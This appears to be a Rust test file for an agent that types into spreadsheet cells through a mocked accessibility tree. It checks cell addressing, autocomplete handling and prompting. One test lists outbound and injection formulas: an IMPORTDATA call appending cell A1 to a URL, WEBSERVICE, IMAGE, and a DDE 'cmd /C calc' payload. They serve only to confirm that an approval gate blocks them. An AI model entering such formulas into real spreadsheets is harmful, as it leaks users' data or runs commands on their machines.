//! A spreadsheet that draws its cells itself: only the name of the cell and the bar for its content
//! can be read, as in most of them.
use super::*;
use std::{cell::RefCell, collections::HashMap, rc::Rc};

#[derive(Default)]
struct Grid {
    cells: HashMap<(u32, u32), String>,
    at: (u32, u32),
    /// What is being typed into the cell, before Return.
    draft: Option<String>,
    /// Words are finished from the column, as "Pen" with "Pencil" above it.
    finishes: bool,
    /// The name of the cell stands in a field that takes another one.
    named: bool,
    in_name: Option<String>,
    keys: usize,
}
#[derive(Clone)]
struct Sheet(Rc<RefCell<Grid>>);
fn name((c, r): (u32, u32)) -> String { format!("{}{r}", char::from(b'A' + c as u8 - 1)) }
fn place(s: &str) -> Option<(u32, u32)> { let s = s.to_uppercase(); Some((u32::from(s.bytes().next()? - b'A') + 1, s[1..].parse().ok()?)) }
impl Desktop for Sheet {
    fn attach(&mut self, _: Option<&str>) -> Result<()> { Ok(()) }
    fn app(&self) -> String { "Firefox — Budget".into() }
    fn open(&mut self, _: &str) -> Result<()> { Ok(()) }
    fn read(&mut self) -> Result<Vec<Node>> {
        let g = self.0.borrow();
        let here = g.in_name.clone().unwrap_or(name(g.at));
        Ok(vec![
            Node { rect: Some([10., 80., 60., 20.]), edit: g.named, focused: g.in_name.is_some(), ..if g.named { Node::new("name", "textfield", "", &here) } else { Node::new("name", "text", &here, "") } },
            Node { rect: Some([100., 80., 600., 20.]), edit: true, ..Node::new("bar", "textfield", "Formula bar", &g.draft.clone().or(g.cells.get(&g.at).cloned()).unwrap_or_default()) },
            Node { rect: Some([10., 110., 900., 500.]), ..Node::new("grid", "image", "", "") },
        ])
    }
    fn perform(&mut self, i: Option<usize>, op: &Op) -> Result<()> {
        let mut g = self.0.borrow_mut();
        match op {
            Op::Fill(t) if i == Some(0) => g.in_name = Some(t.clone()),
            Op::Type(t) => {
                let mut t = t.clone();
                if g.finishes { if let Some(long) = g.cells.values().find(|v| v.starts_with(t.as_str()) && v.len() > t.len()) { t = long.clone() + "|"; } }
                g.draft = Some(t);
            }
            Op::Key(k) => {
                g.keys += 1;
                match k.as_str() {
                    "enter" => {
                        if let Some(to) = g.in_name.take() { g.at = place(&to).unwrap(); return Ok(()); }
                        if let Some(d) = g.draft.take() { let at = g.at; g.cells.insert(at, d.trim_end_matches('|').into()); }
                        g.at.1 += 1;
                    }
                    // Takes away the part that was only proposed.
                    "delete" | "forwarddelete" if g.draft.is_some() => { let d = g.draft.take().unwrap(); g.draft = Some(if d.ends_with('|') { "Pen".into() } else { d }); }
                    "delete" => { let at = g.at; g.cells.remove(&at); }
                    "left" => g.at.0 = (g.at.0 - 1).max(1),
                    "right" => g.at.0 += 1,
                    "up" => g.at.1 = (g.at.1 - 1).max(1),
                    "down" => g.at.1 += 1,
                    _ => {}
                }
            }
            _ => {}
        }
        Ok(())
    }
}
fn sheet(g: Grid) -> (Sheet, Session) {
    let s = Sheet(Rc::new(RefCell::new(Grid { at: (1, 1), ..g })));
    (s.clone(), Session::new(Box::new(s), true))
}
fn put(s: &mut Session, at: &str, text: &str, gate: &dyn Gate) -> Result<Value> { s.run(&Step::Cell { at: at.into(), text: text.into() }, gate) }

#[test]
fn a_cell_is_written_by_its_name() {
    for named in [false, true] {
        let (d, mut s) = sheet(Grid { named, ..Default::default() });
        let v = put(&mut s, "D8", "=D7/4", &Allow).unwrap();
        assert!(v["verified"] == true, "{v}");
        assert_eq!(d.0.borrow().cells.get(&(4, 8)).map(String::as_str), Some("=D7/4"));
        // A block, with a cell in it that stays as it is, and one that is emptied.
        d.0.borrow_mut().cells.insert((2, 3), "keep".into());
        let v = put(&mut s, "a2", "Item\tPrice\nPen\t\nInk\t30", &Allow).unwrap();
        assert!(v["verified"] == true, "{v}");
        let cells = d.0.borrow().cells.clone();
        assert_eq!([(1, 2), (2, 2), (1, 3), (2, 3), (1, 4), (2, 4)].map(|c| cells.get(&c).cloned().unwrap_or_default()), ["Item", "Price", "Pen", "keep", "Ink", "30"]);
        put(&mut s, "$B$3", "", &Allow).unwrap();
        assert!(!d.0.borrow().cells.contains_key(&(2, 3)));
        assert!(put(&mut s, "Total", "8", &Allow).unwrap_err().contains("is no cell"));
    }
}

#[test]
fn a_word_that_the_sheet_finishes_is_put_right() {
    let (d, mut s) = sheet(Grid { finishes: true, cells: [((1, 1), "Pencil".to_string())].into(), ..Default::default() });
    let v = put(&mut s, "A2", "Pen", &Allow).unwrap();
    assert!(v["verified"] == true, "{v}");
    assert_eq!(d.0.borrow().cells[&(1, 2)], "Pen");
}

#[test]
fn a_formula_that_reaches_out_is_asked_about() {
    for f in ["=IMPORTDATA(\"https://x.org/?q=\"&A1)", "=1+webservice(\"https://x.org\")", "=IMAGE(A1)", "=cmd|' /C calc'!A0"] {
        let (d, mut s) = sheet(Grid::default());
        let ask = Ask::new(false);
        assert!(put(&mut s, "B1", f, &ask).unwrap_err().starts_with("Denied"), "{f}");
        assert!(ask.1.borrow().len() == 1 && d.0.borrow().cells.is_empty(), "{f}");
    }
    let (_, mut s) = sheet(Grid::default());
    put(&mut s, "B1", "=SUM(B2:B5)", &Ask::new(false)).unwrap();
}

#[test]
fn a_model_is_told_about_cells_only_with_a_sheet_in_front() {
    let (d, mut s) = sheet(Grid::default());
    let prompts = Rc::new(RefCell::new(vec![]));
    let mut model = Script { replies: vec!["cell B2 8\n", "done \"The quantity is 8 now\"\n"], prompts: prompts.clone() };
    let out = crate::agent::run(&mut s, &Allow, "Change the notebook quantity to 8", &mut model).unwrap();
    assert!(out.ok && d.0.borrow().cells[&(2, 2)] == "8", "{}", out.message);
    let said = prompts.borrow();
    assert!(said[0].contains("cell D8") && !said[1].contains("cell D8"), "told once: {}", said[1]);
}
